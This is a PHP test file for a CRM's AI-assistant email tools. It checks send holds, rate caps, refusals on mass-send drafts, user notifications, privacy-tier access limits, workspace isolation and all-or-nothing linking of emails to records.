it('cancels the caller own held email and nothing else', function (): void {
    $own = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect(emailToolData($this->viewer, CancelEmailTool::class, ['id' => $own['id']])['status'])->toBe('cancelled');

    RelaticleServer::actingAs($this->viewer)
        ->tool(CancelEmailTool::class, ['id' => $own['id']])
        ->assertHasErrors(['Email cannot be cancelled. Status is cancelled.']);

    $teammates = ($this->emailFrom)($this->coworker, ['status' => EmailStatus::QUEUED, 'direction' => EmailDirection::OUTBOUND, 'sent_at' => null]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(CancelEmailTool::class, ['id' => $teammates->id])
        ->assertHasErrors(["Email with ID [{$teammates->id}] not found in your outbox."]);

    expect($teammates->fresh()->status)->toBe(EmailStatus::QUEUED);
});

it('reschedules a held email, never sooner than the hold', function (): void {
    $this->travelTo(now()->startOfSecond());
    $id = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount))['id'];

    $later = emailToolData($this->viewer, RescheduleEmailTool::class, ['id' => $id, 'scheduled_for' => now()->addDays(2)->toIso8601String()]);

    expect($later['scheduled_for'])->toBe(now()->addDays(2)->toIso8601String());

    $sooner = emailToolData($this->viewer, RescheduleEmailTool::class, ['id' => $id, 'scheduled_for' => now()->addSeconds(5)->toIso8601String()]);

    expect($sooner['scheduled_for'])->toBe(now()->addSeconds(300)->toIso8601String())
        ->and(Email::query()->findOrFail($id)->scheduled_for->equalTo(now()->addSeconds(300)))->toBeTrue();
});

it('tells the user when it pulls forward an email they scheduled themselves', function (): void {
    $this->travelTo(now()->startOfSecond());
    $composed = ($this->emailFrom)($this->viewer, ['status' => EmailStatus::QUEUED, 'direction' => EmailDirection::OUTBOUND, 'sent_at' => null, 'creation_source' => EmailCreationSource::COMPOSE, 'scheduled_for' => now()->addDays(7)]);

    $data = emailToolData($this->viewer, RescheduleEmailTool::class, ['id' => $composed->id, 'scheduled_for' => now()->addMinute()->toIso8601String()]);

    expect($data['scheduled_for'])->toBe(now()->addSeconds(300)->toIso8601String())
        ->and(EmailSendHeldNotification::present($this->viewer->notifications()->where('type', EmailSendHeldNotification::class)->sole())->getTitle())->toBe('An AI assistant rescheduled an email');
});

it('requeues a failed email behind the hold and tells the user', function (): void {
    $this->travelTo(now()->startOfSecond());
    $failed = ($this->emailFrom)($this->viewer, ['status' => EmailStatus::FAILED, 'direction' => EmailDirection::OUTBOUND, 'sent_at' => null, 'attempts' => 1, 'last_error' => 'boom']);

    $data = emailToolData($this->viewer, RetryEmailTool::class, ['id' => $failed->id]);

    expect($data['status'])->toBe('queued')
        ->and($data['scheduled_for'])->toBe(now()->addSeconds(300)->toIso8601String())
        ->and($failed->fresh()->attempts)->toBe(1)
        ->and($this->viewer->notifications()->count())->toBe(1);

    RelaticleServer::actingAs($this->viewer)
        ->tool(RetryEmailTool::class, ['id' => $failed->id])
        ->assertHasErrors(['Only failed emails can be retried. Status is queued.']);
});

it('refuses to rewrite a mass send draft, which goes to each person separately', function (): void {
    $draft = ($this->emailFrom)($this->viewer, ['status' => EmailStatus::DRAFT, 'direction' => EmailDirection::OUTBOUND, 'sent_at' => null, 'creation_source' => EmailCreationSource::MASS_SEND, 'subject' => 'Launch']);

    RelaticleServer::actingAs($this->viewer)
        ->tool(UpdateEmailDraftTool::class, draftArguments($this->viewerAccount, ['draft_id' => $draft->id, 'to' => ['a@acme.test', 'b@acme.test']]))
        ->assertHasErrors(['This draft is a mass send, which goes to each person separately. The user can edit it from Drafts in Relaticle.']);

    expect($draft->fresh()->creation_source)->toBe(EmailCreationSource::MASS_SEND)
        ->and($draft->fresh()->subject)->toBe('Launch');
});

it('does not let a retry hold more than ten assistant emails at once', function (): void {
    $this->travelTo(now()->startOfSecond());

    agentEmailsDueAt($this, now()->addMinutes(5));

    $failed = ($this->emailFrom)($this->viewer, ['status' => EmailStatus::FAILED, 'direction' => EmailDirection::OUTBOUND, 'sent_at' => null, 'creation_source' => EmailCreationSource::MCP]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(RetryEmailTool::class, ['id' => $failed->id])
        ->assertHasErrors([agentLimitMessage(now()->addMinutes(5))]);

    expect($failed->fresh()->status)->toBe(EmailStatus::FAILED);
});

it('refuses to send a mass send draft, which goes to each person separately', function (): void {
    $draft = ($this->emailFrom)($this->viewer, ['status' => EmailStatus::DRAFT, 'direction' => EmailDirection::OUTBOUND, 'sent_at' => null, 'creation_source' => EmailCreationSource::MASS_SEND]);
    EmailParticipant::query()->create(['email_id' => $draft->id, 'email_address' => 'a@acme.test', 'role' => EmailParticipantRole::TO]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailDraftTool::class, ['draft_id' => $draft->id])
        ->assertHasErrors(['This draft is a mass send, which goes to each person separately. The user can send it from Drafts in Relaticle.']);

    expect($draft->fresh()->status)->toBe(EmailStatus::DRAFT)
        ->and(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
});

it('keeps a draft whose attachment is not ready and sends nothing', function (): void {
    $draftId = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount))['id'];
    EmailAttachment::query()->create(['email_id' => $draftId, 'filename' => 'deck.pdf', 'mime_type' => 'application/pdf', 'size' => 10, 'storage_path' => null]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailDraftTool::class, ['draft_id' => $draftId])
        ->assertHasErrors(['This draft holds an attachment that is not ready to send. The user can send it from Drafts in Relaticle.']);

    expect(Email::query()->whereKey($draftId)->value('status'))->toBe(EmailStatus::DRAFT)
        ->and(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
});

it('fills merge tags in a sent draft from the first recipient, as the composer does', function (): void {
    $person = People::factory()->recycle([$this->viewer, $this->workspace])->create(['name' => 'Dana Reyes']);
    $emailsField = CustomField::query()
        ->withoutGlobalScopes()
        ->where('tenant_id', $this->workspace->id)
        ->where('entity_type', 'people')
        ->where('code', PeopleField::EMAILS->value)
        ->firstOrFail();
    $person->saveCustomFieldValue($emailsField, ['dana@client.test'], $this->workspace);

    $draftId = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, ['to' => ['dana@client.test'], 'subject' => 'Plan for {name}']))['id'];
    EmailBody::query()->where('email_id', $draftId)->update(['body_html' => '<p>Hi {name},</p>']);

    $email = Email::query()->with('body')->findOrFail(emailToolData($this->viewer, SendEmailDraftTool::class, ['draft_id' => $draftId])['id']);

    expect($email->subject)->toBe('Plan for Dana Reyes')
        ->and($email->body->body_html)->toContain('Hi Dana Reyes,');
});

it('names the date in the notice for a send scheduled past the hour', function (): void {
    $this->travelTo(now()->setDate(2026, 10, 30)->setTime(9, 0));

    emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, ['scheduled_for' => '2026-10-31T14:30:00+00:00']));

    expect(EmailSendHeldNotification::present($this->viewer->notifications()->sole())->getBody())
        ->toContain('on October 31, 2026 2:30 PM.')
        ->not->toContain('minutes');
});

it('leaves a teammate email no record links to out of the list and the read', function (): void {
    $linked = ($this->emailFrom)($this->coworker, ['privacy_tier' => EmailPrivacyTier::FULL]);
    $unlinked = ($this->emailFrom)($this->coworker, ['privacy_tier' => EmailPrivacyTier::FULL], linked: false);
    $own = ($this->emailFrom)($this->viewer);

    expect(array_column(listedEmails($this->viewer), 'id'))->toEqualCanonicalizing([$linked->id, $own->id]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(GetEmailTool::class, ['id' => $unlinked->id])
        ->assertHasErrors(["Email with ID [{$unlinked->id}] not found."]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(GetEmailTool::class, ['id' => $linked->id])
        ->assertOk();
});

it('links an email to a record and reports it linked', function (): void {
    $email = ($this->emailFrom)($this->viewer);
    $company = Company::factory()->create(['workspace_id' => $this->workspace->id]);

    $items = emailToolData($this->viewer, LinkEmailsTool::class, ['links' => [['email_id' => $email->id, 'record_type' => 'company', 'record_id' => $company->id]]])['items'];

    expect($items)->toBe([['email_id' => $email->id, 'record_type' => 'company', 'record_id' => $company->id, 'linked' => true, 'changed' => true]])
        ->and($company->emails()->wherePivot('link_source', 'manual')->pluck('emails.id')->all())->toBe([$email->id]);
});

it('keeps an unlinked person off the email when its links are applied again', function (): void {
    $person = People::factory()->recycle([$this->viewer, $this->workspace])->create(['name' => 'Acme Client']);
    $emailsField = CustomField::query()
        ->withoutGlobalScopes()
        ->where('tenant_id', $this->workspace->id)
        ->where('entity_type', 'people')
        ->where('code', PeopleField::EMAILS->value)
        ->firstOrFail();
    $person->saveCustomFieldValue($emailsField, ['client@acme.test'], $this->workspace);
    $email = ($this->emailFrom)($this->viewer);
    resolve(LinkEmailAction::class)->execute($email);

    expect($person->emails()->pluck('emails.id')->all())->toBe([$email->id]);

    $items = emailToolData($this->viewer, UnlinkEmailsTool::class, ['links' => [['email_id' => $email->id, 'record_type' => 'people', 'record_id' => $person->id]]])['items'];
    resolve(LinkEmailAction::class)->reapply($email->fresh());

    expect($items[0]['linked'])->toBeFalse()
        ->and($person->emails()->count())->toBe(0)
        ->and(EmailLinkSuppression::query()->where('email_id', $email->id)->count())->toBe(1);
});

it('changes nothing when one pair of a link call names an email the caller may not see', function (): void {
    $email = ($this->emailFrom)($this->viewer);
    $private = ($this->emailFrom)($this->coworker, ['privacy_tier' => EmailPrivacyTier::PRIVATE]);
    $company = Company::factory()->create(['workspace_id' => $this->workspace->id]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(LinkEmailsTool::class, ['links' => [
            ['email_id' => $email->id, 'record_type' => 'company', 'record_id' => $company->id],
            ['email_id' => $private->id, 'record_type' => 'company', 'record_id' => $company->id],
        ]])
        ->assertHasErrors(["Email with ID [{$private->id}] not found. Nothing was changed."]);

    expect($company->emails()->count())->toBe(0);
});

it('refuses to link a record from another workspace', function (): void {
    $email = ($this->emailFrom)($this->viewer);
    $foreign = Company::factory()->create(['workspace_id' => Workspace::factory()->create()->id]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(LinkEmailsTool::class, ['links' => [['email_id' => $email->id, 'record_type' => 'company', 'record_id' => $foreign->id]]])
        ->assertHasErrors(["No company with ID [{$foreign->id}] in this workspace. Nothing was changed."]);

    expect($foreign->emails()->count())->toBe(0);
});

it('refuses to link a teammate email the caller sees below full and changes nothing', function (): void {
    $email = ($this->emailFrom)($this->coworker, ['privacy_tier' => EmailPrivacyTier::SUBJECT]);
    $company = Company::factory()->create(['workspace_id' => $this->workspace->id]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(LinkEmailsTool::class, ['links' => [['email_id' => $email->id, 'record_type' => 'company', 'record_id' => $company->id]]])
        ->assertHasErrors(['Only people who hold this conversation, or who were given full access to it, can change its records.']);

    expect($company->emails()->count())->toBe(0);
});

it('links nothing when a pair is refused after every pair was checked', function (): void {
    $own = ($this->emailFrom)($this->viewer);
    $teammates = ($this->emailFrom)($this->coworker, ['privacy_tier' => EmailPrivacyTier::SUBJECT]);
    $company = Company::factory()->create(['workspace_id' => $this->workspace->id]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(LinkEmailsTool::class, ['links' => [
            ['email_id' => $own->id, 'record_type' => 'company', 'record_id' => $company->id],
            ['email_id' => $teammates->id, 'record_type' => 'company', 'record_id' => $company->id],
        ]])
        ->assertHasErrors(['Only people who hold this conversation, or who were given full access to it, can change its records.']);

    expect($company->emails()->count())->toBe(0);
});

it('reports a pair that changed nothing as unchanged', function (): void {
    $email = ($this->emailFrom)($this->viewer);
    $company = Company::factory()->create(['workspace_id' => $this->workspace->id]);
    $pair = ['email_id' => $email->id, 'record_type' => 'company', 'record_id' => $company->id];

    $first = emailToolData($this->viewer, LinkEmailsTool::class, ['links' => [$pair]])['items'];
    $again = emailToolData($this->viewer, LinkEmailsTool::class, ['links' => [$pair]])['items'];
    $unlinked = emailToolData($this->viewer, UnlinkEmailsTool::class, ['links' => [$pair]])['items'];
    $unlinkedAgain = emailToolData($this->viewer, UnlinkEmailsTool::class, ['links' => [$pair]])['items'];

    expect(array_column([...$first, ...$again, ...$unlinked, ...$unlinkedAgain], 'changed'))->toBe([true, false, true, false]);
});

it('lists the link tools only for a token that holds the draft grant', function (): void {
    expect(listedToolNames($this->viewer, ['read', 'update', 'email:read']))->not->toContain('link-emails-tool', 'unlink-emails-tool')
        ->and(listedToolNames($this->viewer, ['read', 'update', 'email:draft']))->toContain('link-emails-tool', 'unlink-emails-tool');
});
